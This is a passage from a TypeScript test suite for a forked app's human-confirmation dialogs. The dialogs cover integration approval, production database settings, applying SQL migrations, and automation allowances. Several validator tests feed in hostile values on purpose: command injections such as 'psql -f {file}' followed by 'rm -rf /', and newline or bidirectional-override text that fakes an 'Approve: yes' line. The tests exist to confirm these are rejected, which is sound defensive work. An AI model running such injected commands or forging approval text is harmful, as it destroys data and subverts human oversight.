		await expect(approveIntegration({ sessionId: "demo-7" })).resolves.toMatchObject({
			status: "error",
			code: "LADO_INTEGRATION_NOT_READY",
			details: { reasons: ["db_change_secrets_missing"] },
		});
		expect(dialog.showMessageBox).not.toHaveBeenCalled();
		expect(calls.map(({ init }) => init.method)).toEqual(["GET", "POST"]);
	});

	it("words the SQL lines from main's catalog in every language", async () => {
		const items: VerifyItem[] = [
			passed,
			{ kind: "db_changes", outcome: "pass", details: { files: [preMerge], modified: [], planned: true } },
		];
		for (const locale of ["en", "zh-CN", "ja", "ko", "es", "fr", "de", "pt-BR"] as const) {
			const { approveIntegration, dialog } = setup(
				{ locale: () => locale },
				{ integrationPreview: () => json(200, integrationPreview({ items, confirm: [] })) },
			);
			await approveIntegration({ sessionId: "demo-7" });
			const catalog = trayCatalogs[locale];
			const detail = dialogOptions(dialog).detail ?? "";
			expect(detail, locale).toContain(catalog["lado.presence.integration.dbFilePreMerge"].replace("{{path}}", preMerge.path));
			expect(detail, locale).toContain(catalog["lado.presence.integration.nextDbChanges"]);
			expect(detail, locale).not.toContain(catalog["lado.presence.integration.nextStatus"]);
		}
	});
});

// LADO fork: the run evidence the worker reported (#123) shows in the
// integration confirmation as one line marked as the worker's report.
describe("approving an integration with run evidence", () => {
	const passed: VerifyItem = { kind: "required_checks", outcome: "pass", details: { required: ["ci"], rulesetRead: true, checks: [] } };
	const noTests: VerifyItem = { kind: "commands", outcome: "confirm", code: "no_tests", details: { runs: [] } };
	const sql: VerifyItem = {
		kind: "db_changes",
		outcome: "pass",
		details: { files: [{ path: "scripts/migrations/003_drop.sql", blobSha: BLOB_C, phase: "after_deploy" }], modified: [], planned: true },
	};
	const evidence = (run?: unknown): VerifyItem => ({
		kind: "evidence",
		outcome: "info",
		// Raw, as the daemon might send it: main reads details.run itself.
		details: (run === undefined ? { criteria: [] } : { criteria: [], run }) as VerifyItem["details"],
	});
	const run = (overrides: Record<string, unknown>) => ({
		state: "none",
		reported: true,
		verifySkill: ".claude/skills/verify/SKILL.md",
		skill: "",
		steps: [],
		result: "",
		reason: "",
		artifacts: [],
		...overrides,
	});

	// The head's lines, from the head line to the blank line before what
	// happens next.
	async function headLinesFor(run: unknown, locale: AppLocale = "en"): Promise<string[]> {
		const items = [passed, noTests, evidence(run), sql];
		const { approveIntegration, dialog } = setup(
			{ locale: () => locale },
			{ integrationPreview: () => json(200, integrationPreview({ items, confirm: ["no_tests"] })) },
		);
		await expect(approveIntegration({ sessionId: "demo-7" })).resolves.toMatchObject({ status: "approved" });
		const lines = dialogOptions(dialog).detail?.split("\n") ?? [];
		return lines.slice(1, lines.indexOf(""));
	}

	it("puts the line after the SQL files and before the things to confirm, for each state", async () => {
		const present = run({
			state: "present",
			skill: "verify",
			steps: ["npm run dev", "open /settings", "click Save"],
			result: "the toast shows",
			artifacts: [
				{ path: "lado/verify/save.png", state: "found", version: 2, sha256: "a".repeat(64) },
				{ path: "lado/verify/app.log", state: "missing", version: 0, sha256: "" },
			],
		});
		expect(await headLinesFor(present)).toEqual([
			"Head: 1234567890ab",
			"Passed: 2 of 3 verification items",
			"SQL after deploy: scripts/migrations/003_drop.sql",
			"    -- c3c3",
			"    ALTER TABLE users",
			"    ADD COLUMN age int;",
			"Run evidence (the worker's report): present (skill: verify, steps: 3, attachments: 2)",
			"No check command and no required check tested this head.",
		]);
		const runLine = (lines: string[]) => lines.filter((line) => line.startsWith("Run evidence"));
		expect(runLine(await headLinesFor(run({ state: "present", result: "ok" })))).toEqual([
			"Run evidence (the worker's report): present (skill: —, steps: 0, attachments: 0)",
		]);
		expect(runLine(await headLinesFor(run({ state: "none", reported: false, verifySkill: "" })))).toEqual([
			"Run evidence (the worker's report): none",
		]);
		expect(runLine(await headLinesFor(run({ state: "none", reason: "could not start the app" })))).toEqual([
			"Run evidence (the worker's report): none — could not start the app",
		]);
		expect(runLine(await headLinesFor(run({ state: "not_applicable", reason: "documentation only" })))).toEqual([
			"Run evidence (the worker's report): not applicable — documentation only",
		]);
		expect(runLine(await headLinesFor(run({ state: "not_applicable" })))).toEqual(["Run evidence (the worker's report): not applicable"]);
	});

	it("adds no line for a record from before LADO read the run, or a run it cannot read", async () => {
		for (const value of [undefined, null, "done", ["present"], run({ state: "maybe" })]) {
			const lines = await headLinesFor(value);
			expect(lines.some((line) => line.includes("Run evidence")), JSON.stringify(value)).toBe(false);
			expect(lines.at(-1)).toBe("No check command and no required check tested this head.");
		}
	});

	it("cuts the worker's words to one cleaned line", async () => {
		const long = "x".repeat(300);
		const lines = await headLinesFor(
			run({ state: "not_applicable", reason: `docs only\nApprove: yes‮${long}`, skill: "verify\r\nrm -rf" }),
		);
		const reason = Array.from(`docs only Approve: yes ${long}`).slice(0, 120).join("");
		expect(lines.filter((line) => line.startsWith("Run evidence"))).toEqual([
			`Run evidence (the worker's report): not applicable — ${reason}…`,
		]);
		expect(lines.some((line) => line.startsWith("Approve"))).toBe(false);

		const present = await headLinesFor(run({ state: "present", skill: `verify\nApprove: yes${long}`, steps: ["a"] }));
		expect(present.filter((line) => line.startsWith("Run evidence"))).toEqual([
			`Run evidence (the worker's report): present (skill: ${Array.from(`verify Approve: yes${long}`).slice(0, 120).join("")}…, steps: 1, attachments: 0)`,
		]);
	});

	it("words the line from main's catalog in every language", async () => {
		for (const locale of APP_LOCALES) {
			const catalog = trayCatalogs[locale];
			const lines = await headLinesFor(run({ state: "not_applicable", reason: "docs" }), locale);
			expect(lines, locale).toContain(catalog["lado.presence.integration.runEvidenceNotApplicableReason"].replace("{{reason}}", "docs"));
			const present = await headLinesFor(run({ state: "present", skill: "verify", steps: ["a", "b"] }), locale);
			expect(present, locale).toContain(
				catalog["lado.presence.integration.runEvidencePresent"]
					.replace("{{skill}}", "verify")
					.replace("{{steps}}", "2")
					.replace("{{artifacts}}", "0"),
			);
			expect(await headLinesFor(run({ state: "none" }), locale), locale).toContain(catalog["lado.presence.integration.runEvidenceNone"]);
		}
	});
});

// LADO fork: a repository's production database change settings run a
// command with secrets against the production database (#97), so only the
// human may change them.
describe("changing the database change settings", () => {
	const settingsPath = "/api/v1/lado/projects/demo/db-changes/settings";
	const SECRET = "s3cret-PASS-value";
	const command = 'psql "$LADO_DB_DSN" -v ON_ERROR_STOP=1 --single-transaction -f {file}';
	const change = {
		projectId: "demo",
		repo: "",
		enabled: true,
		paths: ["scripts/migrations/*.sql", "db/*.sql"],
		command: `  ${command} `,
		timeoutMinutes: 15,
		secretNames: ["LADO_DB_DSN", "LADO_DB_PASSWORD"],
		secrets: { set: { LADO_DB_PASSWORD: SECRET } },
	};

	it("reads the settings, names only what changes without a secret's value, then signs the change against them", async () => {
		const { changeDbChanges, calls, dialog, window } = setup();
		// The renderer cannot add fields or name the base.
		const result = await changeDbChanges({ ...change, base: "0".repeat(64), extra: "ignored" });

		expect(result).toEqual({ status: "changed", settings: dbSettingsResponse([dbRepo({ sha256: "0".repeat(64) })]) });
		expect(dialog.showMessageBox).toHaveBeenCalledWith(
			window,
			expect.objectContaining({
				type: "question",
				message: "Change the production database settings of demo?",
				buttons: ["Cancel", "Change"],
				defaultId: 0,
				cancelId: 0,
			}),
		);
		const en = trayCatalogs.en;
		expect(dialogOptions(dialog).detail).toBe(
			[
				"SQL paths: scripts/migrations/*.sql → scripts/migrations/*.sql, db/*.sql",
				`Command: psql "$LADO_DB_DSN" -v ON_ERROR_STOP=1 -f {file}\n→ ${command}`,
				"Time limit per file: 10 → 15 min",
				"Secret names added: LADO_DB_PASSWORD",
				"New values stored for: LADO_DB_PASSWORD (values are not shown)",
				en["lado.presence.dbChanges.baseline"],
				"",
				en["lado.presence.dbChanges.detail"].replace("{{id}}", "demo"),
			].join("\n"),
		);
		expect(JSON.stringify(dialogOptions(dialog))).not.toContain(SECRET);
		expect(calls.map(({ url, init }) => [init.method, url])).toEqual([
			["GET", `${BASE}${settingsPath}`],
			["PUT", `${BASE}${settingsPath}`],
		]);
		expectSigned(
			calls[1]!,
			"PUT",
			JSON.stringify({
				repo: "",
				enabled: true,
				paths: change.paths,
				command,
				timeoutMinutes: 15,
				secretNames: change.secretNames,
				secrets: { set: { LADO_DB_PASSWORD: SECRET } },
				base: DB_SETTINGS_SHA,
			}),
		);
	});

	it("names turning a workspace repository on, with the files it records as applied", async () => {
		const back = dbRepo({
			repo: "back",
			name: "back",
			enabled: false,
			paths: [],
			command: "",
			secretNames: [],
			storedSecretNames: [],
			sha256: "",
			baselineCommit: undefined,
			enabledAt: undefined,
			updatedAt: undefined,
		});
		const { changeDbChanges, calls, dialog } = setup({}, { dbSettings: () => json(200, dbSettingsResponse([dbRepo(), back])) });
		await changeDbChanges({ ...change, repo: "back", paths: ["sql/*.sql"], timeoutMinutes: 0, secretNames: ["LADO_DB_DSN"], secrets: undefined });
		const en = trayCatalogs.en;
		expect(dialogOptions(dialog).message).toBe("Change the production database settings of back?");
		expect(dialogOptions(dialog).detail?.split("\n\n")[0]).toBe(
			[
				en["lado.presence.dbChanges.turnOn"],
				"SQL paths: — → sql/*.sql",
				`Command: —\n→ ${command}`,
				"Secret names added: LADO_DB_DSN",
				en["lado.presence.dbChanges.baseline"],
			].join("\n"),
		);
		// A repository that never saved settings has no base.
		expect(JSON.parse(String(calls[1]!.init.body))).toMatchObject({ repo: "back", base: "" });
		expect(JSON.parse(String(calls[1]!.init.body))).not.toHaveProperty("secrets");
	});

	it("names turning off and deleting stored values", async () => {
		const current = dbRepo();
		const { changeDbChanges, calls, dialog } = setup();
		await changeDbChanges({ ...current, projectId: "demo", enabled: false, secrets: { remove: ["LADO_DB_DSN"] } });
		const en = trayCatalogs.en;
		expect(dialogOptions(dialog).detail?.split("\n\n")[0]).toBe(
			[en["lado.presence.dbChanges.turnOff"], "Stored values deleted for: LADO_DB_DSN"].join("\n"),
		);
		expect(JSON.parse(String(calls[1]!.init.body))).toMatchObject({ enabled: false, secrets: { remove: ["LADO_DB_DSN"] } });
	});

	it("returns the settings without asking when nothing changes", async () => {
		const current = dbRepo();
		const { changeDbChanges, calls, dialog } = setup();
		await expect(changeDbChanges({ ...current, projectId: "demo", secrets: { remove: ["OTHER_NAME"] } })).resolves.toEqual({
			status: "changed",
			settings: dbSettingsResponse(),
		});
		expect(dialog.showMessageBox).not.toHaveBeenCalled();
		expect(calls.map(({ init }) => init.method)).toEqual(["GET"]);
	});

	it("sends nothing when the human cancels", async () => {
		const { changeDbChanges, calls, dialog } = setup();
		dialog.showMessageBox.mockResolvedValueOnce({ response: 0, checkboxChecked: false });
		await expect(changeDbChanges(change)).resolves.toEqual({ status: "cancelled" });
		expect(calls.map(({ init }) => init.method)).toEqual(["GET"]);
	});

	it("refuses an untrusted sender and settings the daemon would refuse, without asking", async () => {
		const untrusted = setup();
		await expect(untrusted.changeDbChanges(change, { id: 99 })).resolves.toMatchObject({ code: "LADO_PRESENCE_UNTRUSTED_SENDER" });
		expect(untrusted.fetch).not.toHaveBeenCalled();

		const invalid: [unknown, string][] = [
			[{ ...change, projectId: "../demo" }, "LADO_PROJECT_ID_INVALID"],
			[null, "LADO_PROJECT_ID_INVALID"],
			[{ ...change, enabled: "yes" }, "LADO_DB_CHANGE_INVALID"],
			[{ ...change, command: "psql -f {file}\nrm -rf /" }, "LADO_DB_CHANGE_INVALID"],
			[{ ...change, command: "psql -f {file} ‮" }, "LADO_DB_CHANGE_INVALID"],
			[{ ...change, paths: Array.from({ length: 11 }, (_, i) => `db/${i}.sql`) }, "LADO_DB_CHANGE_INVALID"],
			[{ ...change, paths: ["db/*.sql\nTurn off"] }, "LADO_DB_CHANGE_INVALID"],
			[{ ...change, timeoutMinutes: 121 }, "LADO_DB_CHANGE_INVALID"],
			[{ ...change, secretNames: ["lado_db_dsn"] }, "LADO_DB_CHANGE_INVALID"],
			[{ ...change, secrets: { set: { OTHER_NAME: "x" } } }, "LADO_DB_CHANGE_INVALID"],
			[{ ...change, secrets: { set: { LADO_DB_PASSWORD: "line\nbreak" } } }, "LADO_DB_CHANGE_INVALID"],
			[{ ...change, secrets: { set: { LADO_DB_PASSWORD: 7 } } }, "LADO_DB_CHANGE_INVALID"],
			[{ ...change, secrets: { set: { LADO_DB_PASSWORD: "x" }, remove: ["LADO_DB_PASSWORD"] } }, "LADO_DB_CHANGE_INVALID"],
		];
		for (const [input, code] of invalid) {
			const { changeDbChanges, dialog, fetch } = setup();
			await expect(changeDbChanges(input), JSON.stringify(input)).resolves.toMatchObject({ status: "error", code });
			expect(fetch, JSON.stringify(input)).not.toHaveBeenCalled();
			expect(dialog.showMessageBox).not.toHaveBeenCalled();
		}
	});

	it("does not ask about a repository the project does not list or settings it cannot read", async () => {
		const cases: [string, unknown, Routes, string][] = [
			["another repository", { ...change, repo: "other" }, {}, "LADO_DB_CHANGE_INVALID"],
			["unreadable settings", change, { dbSettings: () => json(200, { projectId: "demo", repositories: [{ repo: "" }], sha256: "" }) }, UNREADABLE],
			["another project", change, { dbSettings: () => json(200, { ...dbSettingsResponse(), projectId: "other" }) }, UNREADABLE],
		];
		for (const [name, input, routes, code] of cases) {
			const { changeDbChanges, calls, dialog } = setup({}, routes);
			await expect(changeDbChanges(input), name).resolves.toMatchObject({ status: "error", code });
			expect(dialog.showMessageBox, name).not.toHaveBeenCalled();
			expect(calls.map(({ init }) => init.method), name).toEqual(["GET"]);
		}
	});

	it("returns the daemon's refusal of the change", async () => {
		const refusal = {
			error: "conflict",
			code: "LADO_DB_CHANGE_BASELINE_FAILED",
			message: "LADO could not read the default branch to record its SQL files as applied, so the settings were not saved: fetch failed",
			details: { repo: "", reason: "fetch failed" },
		};
		const { changeDbChanges } = setup({}, { dbSettingsPut: () => json(409, refusal) });
		await expect(changeDbChanges(change)).resolves.toEqual({
			status: "error",
			code: refusal.code,
			message: refusal.message,
			details: refusal.details,
		});
	});

	it("words the change from main's catalog in every language", async () => {
		for (const locale of ["en", "zh-CN", "ja", "ko", "es", "fr", "de", "pt-BR"] as const) {
			const { changeDbChanges, dialog } = setup({ locale: () => locale });
			await changeDbChanges({ ...dbRepo(), projectId: "demo", enabled: false });
			const catalog = trayCatalogs[locale];
			expect(dialogOptions(dialog), locale).toMatchObject({
				message: catalog["lado.presence.dbChanges.title"].replace("{{repo}}", "demo"),
				buttons: [catalog["lado.presence.cancel"], catalog["lado.presence.change"]],
				detail: [catalog["lado.presence.dbChanges.turnOff"], catalog["lado.presence.dbChanges.detail"].replace("{{id}}", "demo")].join("\n\n"),
			});
		}
	});
});

// LADO fork: applying a pull request's SQL by hand runs it against the
// production database (#97), so only the human may start it.
describe("applying database changes", () => {
	const changesPath = "/api/v1/lado/executions/demo-7/db-changes";
	const request = { sessionId: "demo-7", prUrl: PR_URL, phase: "pre_merge" };

	it("reads the run's database changes, names each file with whether it runs, then signs the files it read", async () => {
		const { applyDbChanges, calls, dialog, window } = setup();
		// The renderer cannot name the head or the files.
		const result = await applyDbChanges({ ...request, headSha: "0".repeat(40), files: [] });

		expect(result).toEqual({ status: "queued", run: dbRun({ state: "queued" }) });
		expect(dialog.showMessageBox).toHaveBeenCalledWith(
			window,
			expect.objectContaining({
				type: "question",
				message: "Apply this pull request's SQL again and merge it?",
				buttons: ["Cancel", "Apply"],
				defaultId: 0,
				cancelId: 0,
			}),
		);
		expect(dialogOptions(dialog).detail).toBe(
			[
				`Pull request: ${PR_URL}`,
				"Head: 1234567890ab",
				"",
				"Applied already, skipped: scripts/migrations/001_users.sql",
				"Failed before, runs again: scripts/migrations/002_orders.sql",
				"",
				trayCatalogs.en["lado.presence.dbApply.nextApproval"],
			].join("\n"),
		);
		expect(calls.map(({ url, init }) => [init.method, url])).toEqual([
			["GET", `${BASE}${changesPath}`],
			["POST", `${BASE}${changesPath}/apply`],
		]);
		expectSigned(
			calls[1]!,
			"POST",
			JSON.stringify({
				prUrl: PR_URL,
				headSha: HEAD,
				phase: "pre_merge",
				files: [
					{ path: "scripts/migrations/001_users.sql", blobSha: BLOB_A, phase: "pre_merge" },
					{ path: "scripts/migrations/002_orders.sql", blobSha: BLOB_B, phase: "pre_merge" },
				],
			}),
		);
	});

	it("names after-deploy SQL with its repository and says LADO cannot tell the deploy", async () => {
		const pr = dbPR({ repo: "back", runs: [dbRun({ kind: "after_deploy", trigger: "after_merge", state: "awaiting_human" })] });
		const { applyDbChanges, calls, dialog } = setup({}, { dbChanges: () => json(200, dbExecution([pr])) });
		await applyDbChanges({ ...request, phase: "after_deploy" });
		expect(dialogOptions(dialog).message).toBe("Apply the after-deploy SQL?");
		expect(dialogOptions(dialog).detail).toBe(
			[
				`Pull request: ${PR_URL}`,
				"Repository: back",
				"Head: 1234567890ab",
				"",
				"Runs: scripts/migrations/003_drop.sql",
				"",
				trayCatalogs.en["lado.presence.dbApply.nextAfterDeploy"],
			].join("\n"),
		);
		expect(JSON.parse(String(calls[1]!.init.body)).files).toEqual([
			{ path: "scripts/migrations/003_drop.sql", blobSha: BLOB_C, phase: "after_deploy" },
		]);
	});

	it("warns about an interrupted file of a pull request merged outside LADO", async () => {
		const pr = dbPR({
			runs: [],
			files: [dbFile("scripts/migrations/001_users.sql", BLOB_A, { status: "interrupted", attempts: 1 })],
		});
		const { applyDbChanges, dialog } = setup({}, { dbChanges: () => json(200, dbExecution([pr])) });
		await applyDbChanges(request);
		const en = trayCatalogs.en;
		expect(dialogOptions(dialog).message).toBe(en["lado.presence.dbApply.titleMerged"]);
		expect(dialogOptions(dialog).detail?.split("\n\n").slice(1)).toEqual([
			"Interrupted, runs again: scripts/migrations/001_users.sql",
			en["lado.presence.dbApply.nextMerged"],
			en["lado.presence.dbApply.interruptedWarning"],
		]);
	});

	it("says LADO only merges again when every file is applied and the merge failed", async () => {
		const pr = dbPR({
			files: [dbFile("scripts/migrations/001_users.sql", BLOB_A, { status: "applied", attempts: 1 })],
			runs: [dbRun({ state: "merge_failed" })],
		});
		const { applyDbChanges, dialog } = setup({}, { dbChanges: () => json(200, dbExecution([pr])) });
		await expect(applyDbChanges(request)).resolves.toMatchObject({ status: "queued" });
		expect(dialogOptions(dialog).detail?.split("\n\n").at(-1)).toBe(trayCatalogs.en["lado.presence.dbApply.nextMergeOnly"]);
	});

	it("does not ask about SQL LADO applies now, applied already or does not know", async () => {
		const cases: [string, unknown, DbPR[], string][] = [
			["a queued run", request, [dbPR({ runs: [dbRun({ state: "queued" })] })], "LADO_DB_CHANGE_RUN_STATE"],
			["a done run", request, [dbPR({ runs: [dbRun({ state: "done" })] })], "LADO_DB_CHANGE_RUN_STATE"],
			[
				"a file being applied",
				request,
				[dbPR({ files: [dbFile("scripts/migrations/002_orders.sql", BLOB_B, { status: "applying" })] })],
				"LADO_DB_CHANGE_RUN_STATE",
			],
			[
				"after-deploy SQL applied already",
				{ ...request, phase: "after_deploy" },
				[dbPR({ runs: [], files: [dbFile("scripts/migrations/003_drop.sql", BLOB_C, { phase: "after_deploy", status: "applied" })] })],
				"LADO_DB_CHANGE_RUN_STATE",
			],
			["another pull request", { ...request, prUrl: "https://github.com/acme/demo/pull/8" }, [dbPR()], "LADO_DB_CHANGE_NOT_FOUND"],
			["no file of the phase", request, [dbPR({ files: [dbFile("a.sql", BLOB_C, { phase: "after_deploy" })] })], "LADO_DB_CHANGE_NOT_FOUND"],
			["no head", request, [dbPR({ headSha: "" })], "LADO_DB_CHANGE_NOT_FOUND"],
		];
		for (const [name, input, prs, code] of cases) {
			const { applyDbChanges, calls, dialog } = setup({}, { dbChanges: () => json(200, dbExecution(prs)) });
			await expect(applyDbChanges(input), name).resolves.toMatchObject({ status: "error", code });
			expect(dialog.showMessageBox, name).not.toHaveBeenCalled();
			expect(calls.map(({ init }) => init.method), name).toEqual(["GET"]);
		}
		const unreadable = setup({}, { dbChanges: () => json(200, { sessionId: "demo-7", prs: [{ prUrl: PR_URL }] }) });
		await expect(unreadable.applyDbChanges(request)).resolves.toMatchObject({ code: UNREADABLE });
		expect(unreadable.dialog.showMessageBox).not.toHaveBeenCalled();
	});

	it("refuses an untrusted sender and a request without its pull request or phase", async () => {
		const untrusted = setup();
		await expect(untrusted.applyDbChanges(request, { id: 99 })).resolves.toMatchObject({ code: "LADO_PRESENCE_UNTRUSTED_SENDER" });
		expect(untrusted.fetch).not.toHaveBeenCalled();
		const invalid: [unknown, string][] = [
			[{ ...request, sessionId: "../demo" }, "LADO_SESSION_ID_INVALID"],
			[{ ...request, prUrl: "" }, "LADO_DB_CHANGE_INVALID"],
			[{ ...request, prUrl: `${PR_URL}\nApply` }, "LADO_DB_CHANGE_INVALID"],
			[{ ...request, phase: "later" }, "LADO_DB_CHANGE_INVALID"],
		];
		for (const [input, code] of invalid) {
			const { applyDbChanges, fetch, dialog } = setup();
			await expect(applyDbChanges(input), JSON.stringify(input)).resolves.toMatchObject({ status: "error", code });
			expect(fetch).not.toHaveBeenCalled();
			expect(dialog.showMessageBox).not.toHaveBeenCalled();
		}
	});

	it("sends nothing when the human cancels, and returns the daemon's refusal", async () => {
		const cancelled = setup();
		cancelled.dialog.showMessageBox.mockResolvedValueOnce({ response: 0, checkboxChecked: false });
		await expect(cancelled.applyDbChanges(request)).resolves.toEqual({ status: "cancelled" });
		expect(cancelled.calls.map(({ init }) => init.method)).toEqual(["GET"]);

		const refusal = { error: "conflict", code: "LADO_DB_CHANGE_RUN_STATE", message: "The database change run is not in a state the request may change." };
		const refused = setup({}, { dbApply: () => json(409, refusal) });
		await expect(refused.applyDbChanges(request)).resolves.toEqual({ status: "error", code: refusal.code, message: refusal.message });
	});

	it("words the confirmation from main's catalog in every language", async () => {
		for (const locale of ["en", "zh-CN", "ja", "ko", "es", "fr", "de", "pt-BR"] as const) {
			const { applyDbChanges, dialog } = setup({ locale: () => locale });
			await applyDbChanges(request);
			const catalog = trayCatalogs[locale];
			expect(dialogOptions(dialog), locale).toMatchObject({
				message: catalog["lado.presence.dbApply.titleApproval"],
				buttons: [catalog["lado.presence.cancel"], catalog["lado.presence.dbApply.apply"]],
			});
			expect(dialogOptions(dialog).detail, locale).toContain(catalog["lado.presence.dbApply.nextApproval"]);
		}
	});
});

// LADO fork: a LADO mode project's read-only automation runs its extra
// allowances without the fixed whitelist (#135), so only the human may change
// them.
describe("changing an automation's extra allowances", () => {
	const accessPath = "/api/v1/lado/automations/auto-1/access";
	const allowancesPath = "/api/v1/lado/automations/auto-1/allowances";
	const psql = { kind: "command", value: "psql -X -h db.internal -U readonly app" } as const;
	const api = { kind: "http_get", value: "https://api.example.com/v1/" } as const;
	const readPage = { kind: "tool", value: "mcp__claude-in-chrome__read_page" } as const;

	it("names the automation, what is added and removed and the warning, then signs exactly the list", async () => {
		const saved = automationView({ allowances: [psql, api], allowancesSha256: "e".repeat(64) });
		const { changeAllowances, calls, dialog, window } = setup({}, {
			automationAccess: () => json(200, automationView({ allowances: [readPage] })),
			automationAllowances: () => json(200, saved),
		});
		// The renderer cannot add fields to an allowance or to the request; values are trimmed as the daemon trims them.
		const result = await changeAllowances({
			automationId: "auto-1",
			allowances: [{ ...psql, value: `  ${psql.value} `, note: "x" }, api],
			access: "writes",
		});

		expect(result).toEqual({ status: "changed", view: saved });
		expect(dialog.showMessageBox).toHaveBeenCalledWith(
			window,
			expect.objectContaining({ message: "Change what the automation Morning report may run?", buttons: ["Cancel", "Change"] }),
		);
		expect(dialogOptions(dialog).detail).toBe(
			[
				"Allow command: psql -X -h db.internal -U readonly app",
				"Allow HTTP GET: https://api.example.com/v1/",
				"No longer allow tool: mcp__claude-in-chrome__read_page",
				"",
				"The new list applies to sessions this automation starts from now on.",
				"Project ID: demo",
				"Automation ID: auto-1",
				"",
				trayCatalogs.en["lado.presence.automationAllowances.warning"],
			].join("\n"),
		);
		expect(calls.map(({ url, init }) => [init.method, url])).toEqual([
			["GET", `${BASE}${accessPath}`],
			["PUT", `${BASE}${allowancesPath}`],
		]);
		// The change names the list it compared with.
		expectSigned(calls[1]!, "PUT", JSON.stringify({ allowances: [psql, api], allowancesBase: "d".repeat(64) }));
	});

	it("asks without the warning when allowances are only removed", async () => {
		const { changeAllowances, calls, dialog } = setup({}, { automationAccess: () => json(200, automationView({ allowances: [psql, api] })) });
		const result = await changeAllowances({ automationId: "auto-1", allowances: [api] });
		expect(result).toMatchObject({ status: "changed", view: { allowances: [api] } });
		expect(dialogOptions(dialog).detail).toBe(
			[
				"No longer allow command: psql -X -h db.internal -U readonly app",
				"",
				"The new list applies to sessions this automation starts from now on.\nProject ID: demo\nAutomation ID: auto-1",
			].join("\n"),
		);
		expectSigned(calls[1]!, "PUT", JSON.stringify({ allowances: [api], allowancesBase: "d".repeat(64) }));
	});

	it("sends nothing when the human cancels or the list stays the same", async () => {
		const cancelled = setup();
		cancelled.dialog.showMessageBox.mockResolvedValueOnce({ response: 0, checkboxChecked: false });
		await expect(cancelled.changeAllowances({ automationId: "auto-1", allowances: [psql] })).resolves.toEqual({ status: "cancelled" });
		expect(cancelled.calls.map(({ init }) => init.method)).toEqual(["GET"]);

		const current = automationView({ allowances: [psql, readPage] });
		const same = setup({}, { automationAccess: () => json(200, current) });
		// The same allowances in another order add and remove nothing.
		await expect(same.changeAllowances({ automationId: "auto-1", allowances: [readPage, psql] })).resolves.toEqual({
			status: "changed",
			view: current,
		});
		expect(same.dialog.showMessageBox).not.toHaveBeenCalled();
		expect(same.calls.map(({ init }) => init.method)).toEqual(["GET"]);
	});

	it("refuses allowances it cannot show or the daemon would refuse, before asking", async () => {
		const cases: [unknown, Record<string, unknown>][] = [
			["psql", { index: 0, field: "", reason: "invalid" }],
			[Array.from({ length: 21 }, (_, index) => ({ kind: "tool", value: `mcp__x__t${index}` })), { index: 20, field: "", reason: "too_many" }],
			[["psql"], { index: 0, field: "", reason: "invalid" }],
			[[{ kind: "shell", value: "psql" }], { index: 0, field: "kind", reason: "invalid" }],
			[[{ kind: "command" }], { index: 0, field: "value", reason: "invalid" }],
			[[{ kind: "command", value: "   " }], { index: 0, field: "value", reason: "required" }],
			[[{ kind: "http_get", value: `https://a.example/${"x".repeat(500)}` }], { index: 0, field: "value", reason: "too_long" }],
			[[{ kind: "command", value: "psql\nrm -rf /" }], { index: 0, field: "value", reason: "control_character" }],
			[[{ kind: "tool", value: "read_page‮" }], { index: 0, field: "value", reason: "control_character" }],
			[[psql, { ...psql, value: ` ${psql.value}` }], { index: 1, field: "value", reason: "duplicate" }],
		];
		for (const [allowances, problem] of cases) {
			const { changeAllowances, dialog, fetch } = setup();
			await expect(changeAllowances({ automationId: "auto-1", allowances }), JSON.stringify(problem)).resolves.toMatchObject({
				status: "error",
				code: "LADO_AUTOMATION_ALLOWANCES_INVALID",
				details: { problems: [problem] },
			});
			expect(fetch).not.toHaveBeenCalled();
			expect(dialog.showMessageBox).not.toHaveBeenCalled();
		}
		for (const [input, sender, code] of [
			[{ automationId: "auto-1", allowances: [] }, { id: 99 }, "LADO_PRESENCE_UNTRUSTED_SENDER"],
			[{ automationId: "../auto-1", allowances: [] }, undefined, "LADO_AUTOMATION_ID_INVALID"],
			[{ automationId: "auto/1", allowances: [] }, undefined, "LADO_AUTOMATION_ID_INVALID"],
		] as const) {
			const { changeAllowances, fetch } = setup();
			await expect(changeAllowances(input, sender ?? undefined), code).resolves.toMatchObject({ status: "error", code });
			expect(fetch).not.toHaveBeenCalled();
		}
	});

	it("does not ask when the daemon's view cannot be read, and returns its refusals", async () => {
		for (const view of [automationView({ automationId: "auto-2" }), { ...automationView(), allowancesSha256: "" }, { ...automationView(), allowances: [{ kind: "x", value: "y" }] }]) {
			const { changeAllowances, dialog } = setup({}, { automationAccess: () => json(200, view) });
			await expect(changeAllowances({ automationId: "auto-1", allowances: [psql] })).resolves.toMatchObject({
				status: "error",
				code: "LADO_PRESENCE_ANSWER_UNREADABLE",
			});
			expect(dialog.showMessageBox).not.toHaveBeenCalled();
		}

		const missing = setup({}, {
			automationAccess: () => json(404, { error: "not_found", code: "AUTOMATION_NOT_FOUND", message: "automation not found" }),
		});
		await expect(missing.changeAllowances({ automationId: "auto-1", allowances: [psql] })).resolves.toEqual({
			status: "error",
			code: "AUTOMATION_NOT_FOUND",
			message: "automation not found",
		});
		expect(missing.dialog.showMessageBox).not.toHaveBeenCalled();

		const stale = setup({}, {
			automationAllowances: () =>
				json(409, {
					error: "conflict",
					code: "LADO_AUTOMATION_ALLOWANCES_CHANGED",
					message: "the allowances changed",
					details: { allowancesSha256: "f".repeat(64) },
				}),
		});
		await expect(stale.changeAllowances({ automationId: "auto-1", allowances: [psql] })).resolves.toEqual({
			status: "error",
			code: "LADO_AUTOMATION_ALLOWANCES_CHANGED",
			message: "the allowances changed",
			details: { allowancesSha256: "f".repeat(64) },
		});
	});

	it("words the confirmation from main's catalog in the current language", async () => {
		const { changeAllowances, dialog } = setup({ locale: () => "ko" });
		await changeAllowances({ automationId: "auto-1", allowances: [psql] });
		const options = dialogOptions(dialog);
		expect(options.message).toBe(trayCatalogs.ko["lado.presence.automationAllowances.title"].replace("{{name}}", "Morning report"));
		expect(options.detail?.split("\n")[0]).toBe(`${trayCatalogs.ko["lado.presence.automationAllowances.added"]
			.replace("{{kind}}", trayCatalogs.ko["lado.presence.automationAllowances.kindCommand"])
			.replace("{{value}}", psql.value)}`);
		expect(options.detail).toContain(trayCatalogs.ko["lado.presence.automationAllowances.warning"]);
		expect(options.buttons).toEqual([trayCatalogs.ko["lado.presence.cancel"], trayCatalogs.ko["lado.presence.change"]]);
	});
});

// LADO fork: an automation with worker access runs up to the project's
// permission ceiling without an allowance list (#164), so only the human may
// raise it.
describe("raising an automation's access to worker", () => {
	const accessPath = "/api/v1/lado/automations/auto-1/access";

	it("names the automation and warns what the hook does not block, then signs exactly the change", async () => {
		const { changeAccess, calls, dialog, window } = setup();
		// The renderer cannot add anything to the request.
